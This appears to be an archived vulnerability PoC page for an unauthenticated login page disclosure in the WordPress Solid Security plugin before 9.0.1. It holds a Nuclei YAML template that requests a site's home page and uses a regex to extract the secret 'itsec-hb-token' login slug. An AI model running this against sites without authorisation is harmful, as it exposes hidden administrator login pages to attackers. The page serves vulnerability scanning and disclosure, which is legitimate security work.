---
title: 'wp-better-wp-security-login-disclosure: WordPress Solid Security < 9.0.1 - Unauthenticated Login Page Disclosure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Solid Security
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-better-wp-security-login-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/tKWvSyTMsQ7j93SveK6U0-vuFgvpsCjC2wMb-QKRKnlw6-VKMtR97xQZ_l35FbE_QcTrvBkrcRv2-3UJzC7zY23MUso-B9tFe_T9gqJ_sK3ofzG71zmiQ_rjNCyNBvSoINB6boCQmwinoWg59_gpFHxaLR2MTvI
references:
- https://wpscan.com/vulnerability/b7201fc1-d825-484f-aca9-ba14a968179b/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/better-wp-security/solid-security-basic-900-unauthenticated-login-page-disclosure
- https://patchstack.com/database/wordpress/plugin/better-wp-security/vulnerability/wordpress-solid-security-basic-plugin-9-0-0-unauthenticated-login-page-disclosure-vulnerability
- https://wordpress.org/plugins/better-wp-security/
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-solid-security-901-unauthenticated-login-page-disclosure_28323
- https://solidwp.com/security/
- https://wpscan.com/plugin/better-wp-security/
- https://patchstack.com/database/wordpress/plugin/better-wp-security/vulnerabilities
---

# wp-better-wp-security-login-disclosure: WordPress Solid Security < 9.0.1 - Unauthenticated Login Page Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tKWvSyTMsQ7j93SveK6U0-vuFgvpsCjC2wMb-QKRKnlw6-VKMtR97xQZ_l35FbE_QcTrvBkrcRv2-3UJzC7zY23MUso-B9tFe_T9gqJ_sK3ofzG71zmiQ_rjNCyNBvSoINB6boCQmwinoWg59_gpFHxaLR2MTvI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Solid Security
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Solid Security (formerly iThemes Security/Better WP Security) plugin before 9.0.1 is vulnerable to login page disclosure. When the Hide Backend feature is enabled and comments require user registration, the secret login URL token is exposed in the HTML source via the itsec-hb-token parameter in the comment form login links.

## PoC

```yaml
id: wp-better-wp-security-login-disclosure

info:
  name: WordPress Solid Security < 9.0.1 - Unauthenticated Login Page Disclosure
  author: 0x_Akoko
  severity: medium
  description: |
    WordPress Solid Security (formerly iThemes Security/Better WP Security) plugin before 9.0.1 is vulnerable to login page disclosure. When the Hide Backend feature is enabled and comments require user registration, the secret login URL token is exposed in the HTML source via the itsec-hb-token parameter in the comment form login links.
  reference:
    - https://wordpress.org/plugins/better-wp-security/
    - https://wpscan.com/vulnerability/b7201fc1-d825-484f-aca9-ba14a968179b/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    verified: true
    max-request: 1
  tags: wordpress,wp-plugin,wp,exposure,ithemes,solid-security,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/"

    host-redirects: true
    max-redirects: 3

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "itsec-hb-token=")'
        condition: and

    extractors:
      - type: regex
        name: secret-login-slug
        part: body
        group: 1
        regex:
          - 'itsec-hb-token=([a-zA-Z0-9_-]+)'
# digest: 4b0a004830460221009d0ddf706bfdb081c8a38193b2f3910aae599408bbf878b632739b6e04d743bb022100b43edc259e9f8765b85e83f183c7ec3fa9e8124a5916a287d22a3d04ff3e816b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-better-wp-security-login-disclosure-wordpress-solid-security-9-0-1-unauthenticated-logi.yaml`](../../pocs/2026/2026_wp-better-wp-security-login-disclosure-wordpress-solid-security-9-0-1-unauthenticated-logi.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-better-wp-security-login-disclosure.yaml
- https://wpscan.com/vulnerability/b7201fc1-d825-484f-aca9-ba14a968179b/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/better-wp-security/solid-security-basic-900-unauthenticated-login-page-disclosure
- https://patchstack.com/database/wordpress/plugin/better-wp-security/vulnerability/wordpress-solid-security-basic-plugin-9-0-0-unauthenticated-login-page-disclosure-vulnerability
- https://wordpress.org/plugins/better-wp-security/
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-solid-security-901-unauthenticated-login-page-disclosure_28323
- https://solidwp.com/security/
- https://wpscan.com/plugin/better-wp-security/
- https://patchstack.com/database/wordpress/plugin/better-wp-security/vulnerabilities
